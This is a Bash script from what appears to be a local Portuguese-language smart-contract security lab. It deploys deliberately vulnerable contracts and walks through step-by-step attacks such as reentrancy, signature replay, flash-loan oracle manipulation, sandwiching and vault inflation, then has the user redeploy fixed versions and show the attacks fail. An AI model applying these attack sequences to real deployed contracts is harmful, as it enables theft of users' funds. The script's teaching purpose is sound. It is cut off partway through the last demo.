#!/usr/bin/env bash
# Demonstracoes ao vivo dos ataques. Rode em OUTRO terminal, com ./lab/lab.sh
# ja no ar (ele usa a rede multi-node e faz o deploy).
#
# Para cada ataque ha tres passos independentes:
#   1) Preparar vitima : a wallet que voce escolher financia um contrato
#                        vulneravel novo (so existe para ela);
#   2) Atacar          : ataca o alvo atual e mostra os saldos antes/depois;
#   3) Corrigir        : contratos sao imutaveis, entao "corrigir" = implantar a
#                        versao corrigida e migrar os fundos. Depois, ataque de
#                        novo (passo 2) e veja o ataque falhar.
# Sem preparar nada, o alvo e o contrato vulneravel implantado pelo lab.sh.
# O flash loan nao tem wallet vitima: o alvo e o pool do protocolo.
#
# Uso: ./lab/demo.sh        (rede no ar: ./lab/chain-up.sh)
#
# As txs sao assinadas com as chaves publicas das contas do laboratorio (sem
# impersonation) e "Restaurar" reimplanta os contratos (nao ha como reverter o estado numa
# rede de verdade).
set -euo pipefail

cd "$(dirname "$0")/.."
export PATH="$PATH:$HOME/.foundry/bin"
export LC_NUMERIC=C
source "$(dirname "$0")/chain-lib.sh"  # RPC_URL, CHAIN_ID, CACHE_DIR, key_of, list_accounts

BROADCAST="broadcast/Deploy.s.sol/$CHAIN_ID/run-latest.json"
# Contas #0 (dona dos contratos do deploy) e #1 (atacante) do laboratorio:
# chaves publicas, so servem para a chain local.
OWNER_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
ATTACKER_KEY="0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d"

for bin in cast forge jq; do
  command -v "$bin" >/dev/null || { echo "[erro] '$bin' nao encontrado."; exit 1; }
done
cast chain-id --rpc-url "$RPC_URL" >/dev/null 2>&1 || { echo "[erro] a rede nao responde em $RPC_URL. Rode ./lab/chain-up.sh e depois ./lab/lab.sh (outro terminal)."; exit 1; }
[ -f "$BROADCAST" ] || { echo "[erro] $BROADCAST nao existe. O lab.sh ja terminou o deploy?"; exit 1; }

ATTACKER="$(cast wallet address --private-key "$ATTACKER_KEY")"
OWNER="$(cast wallet address --private-key "$OWNER_KEY")"

# addr <Contrato> [indice]: endereco no ultimo deploy (MockERC20: 0=WETH, 1=XMR).
addr() { jq -r --arg n "$1" --argjson i "${2:-0}" '[.transactions[] | select(.transactionType=="CREATE" and .contractName==$n)][$i].contractAddress' "$BROADCAST"; }

[ "$(cast code "$(addr ReentrancyVault)" --rpc-url "$RPC_URL")" != 0x ] || { echo "[erro] contratos nao encontrados na chain (deploy antigo?). Rode o ./lab/lab.sh de novo."; exit 1; }

eth() { printf '%.4f ETH' "$(cast balance "$1" --ether --rpc-url "$RPC_URL")"; }
tok() { printf '%.2f WETH' "$(cast format-units "$(cast call "$1" 'balanceOf(address)(uint256)' "$2" --rpc-url "$RPC_URL" | awk '{print $1}')" 18)"; }
pool_liq() { printf '%.2f WETH' "$(cast format-units "$(cast call "$1" 'poolBalance()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')" 18)"; }

# signer <chave-privada(66 chars) | endereco(42 chars)> -> flags em SIGNER.
signer() {
  if [ "${#1}" -eq 66 ]; then SIGNER=(--private-key "$1")
  else SIGNER=(--private-key "$(key_of "$1")"); fi  # sem impersonation: so contas do laboratorio
}

# deploy <Arquivo:Contrato> <signer> <valor_wei> [args do construtor...] -> imprime o endereco.
deploy() {
  local contract="$1" value="$3" out; signer "$2"; shift 3
  local args=(); [ $# -gt 0 ] && args=(--constructor-args "$@")
  if ! out="$(forge create "$contract" --rpc-url "$RPC_URL" "${SIGNER[@]}" --value "$value" --broadcast "${args[@]}" 2>&1)"; then
    echo "  FALHOU o deploy: $(echo "$out" | tail -2)" >&2; return 1
  fi
  echo "$out" | grep -o 'Deployed to: 0x[0-9a-fA-F]*' | awk '{print $3}'
}

# send <signer> <alvo> <assinatura> [args]: retorna 0 se confirmou, 1 se reverteu (e explica).
send() {
  local out reason; signer "$1"; shift
  if out="$(cast send "${SIGNER[@]}" "$@" --rpc-url "$RPC_URL" 2>&1)"; then
    echo "  -> transacao CONFIRMADA (veja os saldos)"; return 0
  fi
  reason="$(echo "$out" | grep -oiE 'revert(ed)?:? *[^"]*' | head -1)"
  # 0x118cdaa7 = OwnableUnauthorizedAccount(address), do onlyOwner do OpenZeppelin
  [[ "$reason" == *0x118cdaa7* ]] && reason="acesso negado (onlyOwner: so o dono pode)"
  echo "  -> transacao REVERTIDA: ${reason:-$(echo "$out" | tail -1)}"; return 1
}


# --- Escolha de wallet e valor -------------------------------------------------
# pick_wallet -> PICKED (retorna 1 se a entrada acabou). A conta do atacante fica fora.
pick_wallet() {
  local ws=() lb=() n=0 a i c
  # So contas com chave conhecida (as do laboratorio) assinam daqui; a wallet do MetaMask nao.
  while read -r a; do
    if [ "${a,,}" != "${ATTACKER,,}" ]; then ws+=("$a"); lb+=("Conta #$n"); fi
    n=$((n + 1))
  done < <(list_accounts)
  printf '\n %-3s %-11s %-44s %s\n' "#" "origem" "endereco" "saldo"
  for i in "${!ws[@]}"; do printf ' %-3s %-11s %-44s %s\n' "$((i + 1))" "${lb[$i]}" "${ws[$i]}" "$(eth "${ws[$i]}")"; done
  while true; do
    read -r -p "Wallet vitima (1-${#ws[@]}): " c || return 1
    if [[ "$c" =~ ^[0-9]+$ ]] && [ "$c" -ge 1 ] && [ "$c" -le "${#ws[@]}" ]; then PICKED="${ws[$((c - 1))]}"; return 0; fi
    echo "  Numero invalido."
  done
}
# ask_eth -> ASKED. Inteiro: a reentrancia do PoC saca em pedacos de 1 ETH.
ask_eth() {
  local a
  while true; do
    read -r -p "ETH a colocar no contrato vulneravel (inteiro, ex.: 3): " a || return 1
    if [[ "$a" =~ ^[1-9][0-9]*$ ]]; then ASKED="$a"; return 0; fi
    echo "  Use um numero inteiro maior que zero."
  done
}

# --- Estado: alvo atual de cada ataque -----------------------------------------
declare -A TARGET VICTIM KIND
init_targets() {
  TARGET[reentrancy]="$(addr ReentrancyVault)"
  TARGET[txorigin]="$(addr TxOriginWallet)"
  TARGET[treasury]="$(addr UnprotectedTreasury)"
  TARGET[flash]="$(addr LendingPoolVulnerable)"
  TARGET[overflow]="$(addr UncheckedBatchToken)"
  TARGET[vault]=""  # idem: token + vault criados por quem prepara a vitima
  VTOKEN=""
  TARGET[replay]="" # idem: o cofre e implantado por quem prepara a vitima
  TARGET[proxy]=""  # sem alvo fixo: o proxy e implantado por quem prepara a vitima (opcao 1)
  TARGET[sandwich]=""  # roteador vulneravel/corrigido do mercado criado por quem prepara a vitima
  SWAP_A=""; SWAP_B=""; SWAP_F=""; SWAP_R=""
  TARGET[ro]=""; RO_L=""; RO_V=0
  TARGET[gov]=""; GOV_T=""; GOV_L=""
  TARGET[liq]=""; LQ_P=""  # mercado de emprestimo + par criados por quem prepara a vitima
  local k; for k in reentrancy txorigin treasury flash overflow proxy replay vault sandwich liq gov ro; do VICTIM[$k]="$OWNER"; KIND[$k]=vulneravel; done
}

# --- 1) Preparar vitima --------------------------------------------------------
prepare() {
  local k="$1" w x v t l
  pick_wallet || return 0; w="$PICKED"
  if [ "$k" = vault ] || [ "$k" = sandwich ] || [ "$k" = liq ]; then x=0; v=0  # o deposito do vault e em tokens (mint aberto), nao em ETH
  else ask_eth || return 0; x="$ASKED"; v="$(cast to-wei "$x")"; fi
  case "$k" in
    reentrancy)
      t="$(deploy src/vulnerable/ReentrancyVault.sol:ReentrancyVault "$w" 0)" || return 0
      send "$w" "$t" 'deposit()' --value "$v" || return 0 ;;
    txorigin) t="$(deploy src/vulnerable/TxOriginWallet.sol:TxOriginWallet "$w" "$v")" || return 0 ;;
    treasury) t="$(deploy src/vulnerable/UnprotectedTreasury.sol:UnprotectedTreasury "$w" "$v")" || return 0 ;;
    replay) # o dev implanta o cofre com fundos; o signer (conta #6) autoriza os saques por assinatura
      t="$(deploy src/vulnerable/SignatureReplayVault.sol:SignatureReplayVault "$w" "$v" "$(account_addr 6)")" || return 0 ;;
    vault) # token + vault vulneravel; a wallet escolhida sera a vitima (depositante)
      VTOKEN="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Token do cofre" TKN)" || return 0
      t="$(deploy src/protocol/MiniVault.sol:MiniVaultVulnerable "$w" 0 "$VTOKEN")" || return 0 ;;
    sandwich) # tokens A/B, fabrica, par com 100.000 de cada e o roteador vulneravel; a wallet escolhida sera a vitima (e LP)
      SWAP_A="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Token A" TKA)" || return 0
      SWAP_B="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Token B" TKB)" || return 0
      SWAP_F="$(deploy src/protocol/MiniSwapFactory.sol:MiniSwapFactory "$w" 0)" || return 0
      t="$(deploy src/protocol/MiniSwapRouter.sol:MiniSwapRouterVulnerable "$w" 0 "$SWAP_F")" || return 0
      send "$w" "$SWAP_F" 'createPair(address,address)' "$SWAP_A" "$SWAP_B" >/dev/null || return 0
      local liq; liq="$(cast to-wei 100000)"
      for x in "$SWAP_A" "$SWAP_B"; do send "$w" "$x" 'mint(address,uint256)' "$w" "$liq" >/dev/null; send "$w" "$x" 'approve(address,uint256)' "$t" "$liq" >/dev/null; done
      send "$w" "$t" 'addLiquidity(address,address,uint256,uint256,address)' "$SWAP_A" "$SWAP_B" "$liq" "$liq" "$w" >/dev/null || return 0 ;;
    ro) # pool de cotas VULNERAVEL + consumidor (ShareLender); a vitima deposita o ETH informado e registra divida de 80%
      t="$(deploy src/vulnerable/ReadOnlyReentrancyPool.sol:SharePool "$w" 0)" || return 0
      RO_L="$(deploy src/vulnerable/ReadOnlyReentrancyPool.sol:ShareLender "$w" 0 "$t")" || return 0
      RO_V="$v"
      send "$w" "$t" 'deposit()' --value "$v" >/dev/null || return 0
      send "$w" "$RO_L" 'registerDebt(uint256)' "$(echo "$v*8/10" | bc)" >/dev/null || return 0 ;;
    gov) # token de governanca + flash lender (1.000 GOV) + governor SEM snapshot com o tesouro em ETH; quorum 600 GOV
      GOV_T="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Gov" GOV)" || return 0
      GOV_L="$(deploy src/mocks/SimpleFlashLender.sol:SimpleFlashLender "$w" 0 "$GOV_T" 0)" || return 0
      send "$w" "$GOV_T" 'mint(address,uint256)' "$GOV_L" "$(cast to-wei 1000)" >/dev/null || return 0
      send "$w" "$GOV_T" 'mint(address,uint256)' "$w" "$(cast to-wei 400)" >/dev/null || return 0
      t="$(deploy src/vulnerable/SnapshotlessGovernor.sol:SnapshotlessGovernor "$w" "$v" "$GOV_T" "$(cast to-wei 600)")" || return 0 ;;
    liq) # tokens A/B, par com 100.000 de cada, roteador e o MiniLend VULNERAVEL (preco spot, close factor 100%) com 300.000 A de liquidez
      SWAP_A="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Token A" TKA)" || return 0
      SWAP_B="$(deploy src/mocks/MockERC20.sol:MockERC20 "$w" 0 "Token B" TKB)" || return 0
      SWAP_F="$(deploy src/protocol/MiniSwapFactory.sol:MiniSwapFactory "$w" 0)" || return 0
      SWAP_R="$(deploy src/protocol/MiniSwapRouter.sol:MiniSwapRouterVulnerable "$w" 0 "$SWAP_F")" || return 0
      send "$w" "$SWAP_F" 'createPair(address,address)' "$SWAP_A" "$SWAP_B" >/dev/null || return 0
      LQ_P="$(cast call "$SWAP_F" 'getPair(address,address)(address)' "$SWAP_A" "$SWAP_B" --rpc-url "$RPC_URL")"
      local liq; liq="$(cast to-wei 100000)"
      for x in "$SWAP_A" "$SWAP_B"; do send "$w" "$x" 'mint(address,uint256)' "$w" "$liq" >/dev/null; send "$w" "$x" 'approve(address,uint256)' "$SWAP_R" "$liq" >/dev/null; done
      send "$w" "$SWAP_R" 'addLiquidity(address,address,uint256,uint256,address)' "$SWAP_A" "$SWAP_B" "$liq" "$liq" "$w" >/dev/null || return 0
      x="$(deploy src/protocol/PriceSources.sol:SpotPriceSource "$w" 0 "$LQ_P" "$SWAP_B")" || return 0
      t="$(deploy src/protocol/MiniLend.sol:MiniLend "$w" 0 "$SWAP_B" "$SWAP_A" "$x" 10000)" || return 0
      send "$w" "$SWAP_A" 'mint(address,uint256)' "$w" "$(cast to-wei 300000)" >/dev/null; send "$w" "$SWAP_A" 'approve(address,uint256)' "$t" "$(cast max-uint)" >/dev/null
      send "$w" "$t" 'supply(uint256)' "$(cast to-wei 300000)" >/dev/null || return 0 ;;
    proxy) # deploy do dev: logica + proxy com fundos; initialize() ainda NAO chamado (a janela do ataque)
      l="$(deploy src/vulnerable/UninitializedProxy.sol:VaultLogic "$w" 0)" || return 0
      t="$(deploy src/vulnerable/UninitializedProxy.sol:VaultProxy "$w" "$v" "$l")" || return 0 ;;
  esac
  TARGET[$k]="$t"; VICTIM[$k]="$w"; KIND[$k]=vulneravel
  if [ "$k" = ro ]; then echo "  Pool pronta: $t (consumidor $RO_L). A wallet $w depositou $x ETH e deve 80% disso: posicao saudavel."
  elif [ "$k" = gov ]; then echo "  Governor pronto: $t com $x ETH de tesouro (token $GOV_T, flash lender com 1.000 GOV, quorum 600). Quem vota pesa o balanceOf NO MOMENTO do voto."
  elif [ "$k" = liq ]; then echo "  Mercado pronto: MiniLend $t (preco SPOT do par $LQ_P, liquida 100% da divida). A wallet $w sera a vitima (tomadora)."
  elif [ "$k" = sandwich ]; then echo "  Mercado pronto: roteador $t (A=$SWAP_A, B=$SWAP_B, pool 100.000/100.000). A wallet $w sera a vitima (troca 10.000 A)."
  elif [ "$k" = vault ]; then echo "  Vault pronto: $t (token $VTOKEN). A wallet $w sera a vitima (depositante)."
  else echo "  Vitima pronta: contrato $t com $x ETH de $w (saldo da wallet agora: $(eth "$w"))"; fi
}

# Marca o evento no painel (./lab/dashboard.sh), se estiver rodando. Falha em silencio.
mark() {
  curl -s -m 1 -X POST "http://127.0.0.1:${DASH_PORT:-8787}/event" -H 'Content-Type: application/json' \
    -d "{\"severity\":\"$1\",\"title\":\"$2\",\"detail\":\"$3\"}" >/dev/null 2>&1 || true
}

# --- 2) Atacar -----------------------------------------------------------------
atk_reentrancy() {
  mark critica "Ataque: reentrancia" "iniciado pelo demo.sh"
  local vault="${TARGET[reentrancy]}" atk
  echo "  Alvo (${KIND[reentrancy]}): $vault | vitima: ${VICTIM[reentrancy]}"
  echo "  Saldo do cofre ANTES : $(eth "$vault")"
  atk="$(deploy src/exploits/ReentrancyAttacker.sol:ReentrancyAttacker "$ATTACKER_KEY" 0 "$vault")" || return 0
  echo "  Atacante deposita 1 ETH e chama withdraw() (contrato $atk)..."
  send "$ATTACKER_KEY" "$atk" 'attack()' --value 1ether || true
  echo "  Saldo do cofre DEPOIS: $(eth "$vault")"
  echo "  Contrato atacante    : $(eth "$atk")  (entrou com 1 ETH)"
}

atk_txorigin() {
  mark critica "Ataque: phishing tx.origin" "iniciado pelo demo.sh"
  local wallet="${TARGET[txorigin]}" victim="${VICTIM[txorigin]}" isca
  echo "  Alvo (${KIND[txorigin]}): $wallet | dona (vitima): $victim"
  echo "  Carteira ANTES : $(eth "$wallet")   | atacante: $(eth "$ATTACKER")"
  isca="$(deploy src/exploits/PhishingAttacker.sol:PhishingAttacker "$ATTACKER_KEY" 0 "$wallet" "$ATTACKER")" || return 0
  echo "  A VITIMA chama claimReward() na isca $isca (achando que e um airdrop)..."
  send "$victim" "$isca" 'claimReward()' || true
  echo "  Carteira DEPOIS: $(eth "$wallet")   | atacante: $(eth "$ATTACKER")"
}

atk_treasury() {
  mark critica "Ataque: controle de acesso" "iniciado pelo demo.sh"
  local t="${TARGET[treasury]}"
  echo "  Alvo (${KIND[treasury]}): $t | dono (vitima): ${VICTIM[treasury]}"
  echo "  Tesouraria ANTES : $(eth "$t")   | atacante: $(eth "$ATTACKER")"
  echo "  Atacante (NAO e o dono) chama withdrawAll()..."
  send "$ATTACKER_KEY" "$t" 'withdrawAll()' || true
  echo "  Tesouraria DEPOIS: $(eth "$t")   | atacante: $(eth "$ATTACKER")"
}

atk_flash() {
  mark critica "Ataque: flash loan + oraculo" "iniciado pelo demo.sh"
  local pool="${TARGET[flash]}" tka tkb amm lender atk
  tka="$(addr MockERC20 0)"; tkb="$(addr MockERC20 1)"; amm="$(addr SimpleAMM)"; lender="$(addr SimpleFlashLender)"
  echo "  Alvo (${KIND[flash]}): $pool"
  echo "  Liquidez do pool ANTES: $(pool_liq "$pool")   | lucro do atacante: $(tok "$tka" "$ATTACKER")"
  atk="$(deploy src/exploits/FlashLoanOracleAttacker.sol:FlashLoanOracleAttacker "$ATTACKER_KEY" 0 "$tka" "$tkb" "$amm" "$lender" "$pool" "$ATTACKER")" || return 0
  echo "  Atacante (sem capital) pega flash loan de 20000 WETH, manipula a AMM e empresta do pool..."
  send "$ATTACKER_KEY" "$atk" 'attack(uint256)' "$(cast to-wei 20000)" || true
  echo "  Liquidez do pool DEPOIS: $(pool_liq "$pool")   | lucro do atacante: $(tok "$tka" "$ATTACKER")"
}

atk_overflow() {
  mark critica "Ataque: overflow em unchecked" "iniciado pelo demo.sh"
  local t="${TARGET[overflow]}" r1 r2 half=57896044618658097711785492504343953926634992332820282019728792003956564819968 bal
  [ "$t" != null ] || { echo "  Sem UncheckedBatchToken no deploy: rode o ./lab/lab.sh de novo (opcao r aqui reimplanta)."; return 0; }
  # receptores novos a cada ataque: o `balanceOf += valor` e checado, entao reusar um receptor estouraria na 2a vez
  r1="$(cast to-check-sum-address "0x$(cast keccak "r1-$RANDOM-$(date +%s%N)" | tail -c 41)")"; r2="$(cast to-check-sum-address "0x$(cast keccak "r2-$RANDOM-$(date +%s%N)" | tail -c 41)")"
  bal() { cast call "$t" 'balanceOf(address)(uint256)' "$1" --rpc-url "$RPC_URL" | awk '{print $1}'; }
  echo "  Alvo (${KIND[overflow]}): $t"
  echo "  Saldo do atacante ANTES: $(bal "$ATTACKER") | receptor 1: $(bal "$r1")"
  echo "  Atacante (saldo 0) manda lote de 2 receptores x 2^255. Total = 2^256, que vira 0 no unchecked..."
  send "$ATTACKER_KEY" "$t" 'batchTransfer(address[],uint256)' "[$r1,$r2]" "$half" || true
  echo "  Saldo do atacante DEPOIS: $(bal "$ATTACKER") | receptor 1: $(bal "$r1")"
  echo "  (vulneravel: receptor 1 ganha 2^255 do nada. corrigido: transacao REVERTIDA, Panic 0x11)"
}

atk_proxy() {
  mark critica "Ataque: proxy nao inicializado" "iniciado pelo demo.sh"
  local p="${TARGET[proxy]}"
  [ -n "$p" ] || { echo "  Sem proxy: use 1) Preparar vitima (a wallet escolhida implanta o proxy com fundos)."; return 0; }
  owner() { cast call "$p" 'owner()(address)' --rpc-url "$RPC_URL"; }
  echo "  Alvo (${KIND[proxy]}): $p | dev (vitima): ${VICTIM[proxy]}"
  echo "  Proxy ANTES: $(eth "$p") | dono: $(owner) | atacante: $(eth "$ATTACKER")"
  echo "  Atacante chama initialize(atacante) no proxy (o dev ainda nao chamou)..."
  send "$ATTACKER_KEY" "$p" 'initialize(address)' "$ATTACKER" || true
  echo "  ... e sweep(atacante) para levar o ETH:"
  send "$ATTACKER_KEY" "$p" 'sweep(address)' "$ATTACKER" || true
  echo "  Proxy DEPOIS: $(eth "$p") | dono: $(owner) | atacante: $(eth "$ATTACKER")"
}

# replay_sig <cofre> <destinatario> <valor_wei>: assina (com a conta #6, o signer) a autorizacao de saque.
# Vulneravel: hash = keccak(to, amount). Corrigido: o cofre calcula o digest com chainId, endereco e nonce.
replay_sig() {
  local t="$1" to="$2" amt="$3" h
  if [ "${KIND[replay]}" = vulneravel ]; then h="$(cast keccak "$(cast concat-hex "$to" "$(cast to-uint256 "$amt")")")"
  else h="$(cast call "$t" 'digest(address,uint256,uint256)(bytes32)' "$to" "$amt" "$(cast call "$t" 'nonce()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')" --rpc-url "$RPC_URL")"; fi
  cast wallet sign --no-hash --private-key "$(account_key 6)" "$h"
}

atk_replay() {
  mark critica "Ataque: replay de assinatura" "iniciado pelo demo.sh"
  local t="${TARGET[replay]}" amt sig i
  [ -n "$t" ] || { echo "  Sem cofre: use 1) Preparar vitima (a wallet escolhida implanta o cofre com fundos)."; return 0; }
  amt="$(cast to-wei 0.5)"
  echo "  Alvo (${KIND[replay]}): $t | dev (vitima): ${VICTIM[replay]}"
  echo "  Cofre ANTES: $(eth "$t") | atacante: $(eth "$ATTACKER")"
  sig="$(replay_sig "$t" "$ATTACKER" "$amt")"
  echo "  O signer (conta #6) assina UMA autorizacao: pagar 0,5 ETH ao atacante. Assinatura: ${sig:0:22}..."
  echo "  Uso legitimo (saque #1):"
  send "$ATTACKER_KEY" "$t" 'withdraw(address,uint256,bytes)' "$ATTACKER" "$amt" "$sig" || true
  for i in 2 3 4 5 6 7 8 9 10 11; do
    echo "  Replay (saque #$i) com a MESMA assinatura:"
    send "$ATTACKER_KEY" "$t" 'withdraw(address,uint256,bytes)' "$ATTACKER" "$amt" "$sig" || break
  done
  echo "  Cofre DEPOIS: $(eth "$t") | atacante: $(eth "$ATTACKER")"
}

# tkn <conta>: saldo do token do vault, em unidades inteiras (2 casas)
tkn() { printf '%.2f' "$(cast format-units "$(cast call "$VTOKEN" 'balanceOf(address)(uint256)' "$1" --rpc-url "$RPC_URL" | awk '{print $1}')" 18)"; }

atk_vault() {
  mark critica "Ataque: inflacao do 1o depositor" "iniciado pelo demo.sh"
  local t="${TARGET[vault]}" v="${VICTIM[vault]}" d shares eve0
  [ -n "$t" ] || { echo "  Sem vault: use 1) Preparar vitima (a wallet escolhida implanta token + vault)."; return 0; }
  d="$(cast to-wei 10000)"
  echo "  Alvo (${KIND[vault]}): $t | vitima (depositante): $v | Eve = atacante ($ATTACKER)"
  # a Eve (atacante) comeca com 10.000 TKN + 1 unidade; a vitima com 10.000 TKN (mint do token e aberto no lab)
  send "$ATTACKER_KEY" "$VTOKEN" 'mint(address,uint256)' "$ATTACKER" "$d" >/dev/null; send "$ATTACKER_KEY" "$VTOKEN" 'mint(address,uint256)' "$ATTACKER" 1 >/dev/null
  send "$v" "$VTOKEN" 'mint(address,uint256)' "$v" "$d" >/dev/null
  send "$ATTACKER_KEY" "$VTOKEN" 'approve(address,uint256)' "$t" "$(cast max-uint)" >/dev/null
  eve0="$(tkn "$ATTACKER")"; echo "  Eve ANTES: $eve0 TKN | vitima: $(tkn "$v") TKN"
  echo "  1) Eve deposita 1 unidade (1 cota):"; send "$ATTACKER_KEY" "$t" 'deposit(uint256,address)' 1 "$ATTACKER" || true
  echo "  2) Eve DOA 10.000 TKN direto ao vault (transfer, sem deposit): cada cota passa a valer ~10.000 TKN"
  send "$ATTACKER_KEY" "$VTOKEN" 'transfer(address,uint256)' "$t" "$d" || true
  echo "  3) A vitima deposita 10.000 TKN:"
  send "$v" "$VTOKEN" 'approve(address,uint256)' "$t" "$d" >/dev/null; send "$v" "$t" 'deposit(uint256,address)' "$d" "$v" || true
  shares="$(cast call "$t" 'balanceOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "     cotas da vitima: $shares (vulneravel: 0 = o deposito virou da Eve; corrigido: > 0)"
  echo "  4) Eve resgata a cota dela:"
  send "$ATTACKER_KEY" "$t" 'redeem(uint256,address,address)' "$(cast call "$t" 'balanceOf(address)(uint256)' "$ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')" "$ATTACKER" "$ATTACKER" || true
  echo "  Eve DEPOIS: $(tkn "$ATTACKER") TKN (antes: $eve0) | vitima: $(tkn "$v") TKN | vault: $(tkn "$t") TKN"
}

atk_sandwich() {
  mark critica "Ataque: sanduiche / slippage" "iniciado pelo demo.sh"
  local g0 r="${TARGET[sandwich]}" v="${VICTIM[sandwich]}" vi ev q min dl=99999999999 got a0 a1
  [ -n "$r" ] && [ -n "$SWAP_A" ] || { echo "  Sem mercado: use 1) Preparar vitima (a wallet escolhida implanta tokens, pool e roteador)."; return 0; }
  vi="$(cast to-wei 10000)"; ev="$(cast to-wei 40000)"
  echo "  Alvo (${KIND[sandwich]}): roteador $r | vitima: $v | Eve = atacante ($ATTACKER)"
  send "$v" "$SWAP_A" 'mint(address,uint256)' "$v" "$vi" >/dev/null; send "$ATTACKER_KEY" "$SWAP_A" 'mint(address,uint256)' "$ATTACKER" "$ev" >/dev/null
  for x in "$SWAP_A" "$SWAP_B"; do send "$ATTACKER_KEY" "$x" 'approve(address,uint256)' "$r" "$(cast max-uint)" >/dev/null; done
  send "$v" "$SWAP_A" 'approve(address,uint256)' "$r" "$vi" >/dev/null
  q="$(cast call "$r" 'quote(address,address,uint256)(uint256)' "$SWAP_A" "$SWAP_B" "$vi" --rpc-url "$RPC_URL" | awk '{print $1}')"; min="$(echo "$q*98/100" | bc)"
  a0="$(tkn_of "$SWAP_A" "$ATTACKER")"
  echo "  Cotacao justa: 10000 A -> $(cast format-units "$q" 18 | cut -c1-9) B; a vitima aceita no minimo 98% disso."
  echo "  1) Eve compra B com 40.000 A ANTES da vitima (front-run): o preco de B sobe"
  send "$ATTACKER_KEY" "$r" 'swapExactTokensForTokens(uint256,uint256,address,address,address,uint256)' "$ev" 0 "$SWAP_A" "$SWAP_B" "$ATTACKER" "$dl" || true
  g0="$(cast call "$SWAP_B" 'balanceOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  2) A vitima troca 10.000 A com minOut (98% da cotacao):"
  send "$v" "$r" 'swapExactTokensForTokens(uint256,uint256,address,address,address,uint256)' "$vi" "$min" "$SWAP_A" "$SWAP_B" "$v" "$dl" || true
  got="$(echo "$(cast call "$SWAP_B" 'balanceOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}') - $g0" | bc)"
  echo "     vitima recebeu $(cast format-units "$got" 18 | cut -c1-9) B (minimo aceito: $(cast format-units "$min" 18 | cut -c1-9) B; 0 = a troca reverteu e ela manteve os A)"
  echo "  3) Eve vende todo o B de volta (back-run):"
  send "$ATTACKER_KEY" "$r" 'swapExactTokensForTokens(uint256,uint256,address,address,address,uint256)' "$(cast call "$SWAP_B" 'balanceOf(address)(uint256)' "$ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')" 0 "$SWAP_B" "$SWAP_A" "$ATTACKER" "$dl" || true
  a1="$(tkn_of "$SWAP_A" "$ATTACKER")"
  echo "  Eve: $a0 A -> $a1 A (vulneravel: lucro tirado da vitima; corrigido: prejuizo em taxas)"
}
atk_liq() {
  mark critica "Ataque: liquidacao abusiva" "iniciado pelo demo.sh"
  local l="${TARGET[liq]}" v="${VICTIM[liq]}" d dump dl=99999999999 c0 c1 d0 d1
  [ -n "$l" ] && [ -n "$SWAP_A" ] || { echo "  Sem mercado: use 1) Preparar vitima (a wallet escolhida implanta pool e mercado de emprestimo)."; return 0; }
  d="$(cast to-wei 10000)"; dump="$(cast to-wei 15000)"
  echo "  Alvo (${KIND[liq]}): MiniLend $l | vitima (tomadora): $v | Eve = atacante ($ATTACKER)"
  echo "  1) A vitima deposita 10.000 B de colateral e toma 7.000 A (70%: posicao saudavel):"
  send "$v" "$SWAP_B" 'mint(address,uint256)' "$v" "$d" >/dev/null; send "$v" "$SWAP_B" 'approve(address,uint256)' "$l" "$d" >/dev/null
  send "$v" "$l" 'depositCollateral(uint256)' "$d" >/dev/null; send "$v" "$l" 'borrow(uint256)' "$(cast to-wei 7000)" || true
  echo "     liquidavel? $(cast call "$l" 'isLiquidatable(address)(bool)' "$v" --rpc-url "$RPC_URL")  | divida: $(tkn_of_val "$(cast call "$l" 'debtOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}')") A"
  echo "  2) Eve vende 15.000 B na pool: o preco do colateral cai"
  send "$ATTACKER_KEY" "$SWAP_B" 'mint(address,uint256)' "$ATTACKER" "$dump" >/dev/null; send "$ATTACKER_KEY" "$SWAP_B" 'approve(address,uint256)' "$SWAP_R" "$dump" >/dev/null
  send "$ATTACKER_KEY" "$SWAP_R" 'swapExactTokensForTokens(uint256,uint256,address,address,address,uint256)' "$dump" 0 "$SWAP_B" "$SWAP_A" "$ATTACKER" "$dl" || true
  send "$ATTACKER_KEY" "$SWAP_A" 'approve(address,uint256)' "$l" "$(cast max-uint)" >/dev/null
  echo "     liquidavel agora? $(cast call "$l" 'isLiquidatable(address)(bool)' "$v" --rpc-url "$RPC_URL")  (true = o mercado acha que a posicao esta insolvente)"
  c0="$(cast call "$l" 'collateralOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  3) Eve tenta liquidar a vitima (7.000 A):"
  send "$ATTACKER_KEY" "$l" 'liquidate(address,uint256)' "$v" "$(cast to-wei 7000)" || true
  c1="$(cast call "$l" 'collateralOf(address)(uint256)' "$v" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  Colateral da vitima: $(tkn_of_val "$c0") B -> $(tkn_of_val "$c1") B (vulneravel: quase tudo foi para a Eve; corrigido: reverte 'posicao saudavel')"
}
atk_ro() {
  mark critica "Ataque: reentrancia somente-leitura" "iniciado pelo demo.sh"
  local p="${TARGET[ro]}" v="${VICTIM[ro]}" atk
  [ -n "$p" ] && [ -n "$RO_L" ] || { echo "  Sem pool: use 1) Preparar vitima (a wallet escolhida deposita e registra a divida)."; return 0; }
  echo "  Alvo (${KIND[ro]}): pool $p | consumidor $RO_L | vitima: $v (liquidada? $(cast call "$RO_L" 'liquidated(address)(bool)' "$v" --rpc-url "$RPC_URL"))"
  atk="$(deploy src/exploits/ReadOnlyReentrancyAttacker.sol:ReadOnlyReentrancyAttacker "$ATTACKER_KEY" 0 "$p" "$RO_L")" || return 0
  echo "  A Eve deposita o mesmo valor na pool e saca tudo; no callback do saque o price() da pool esta errado e ela liquida a vitima:"
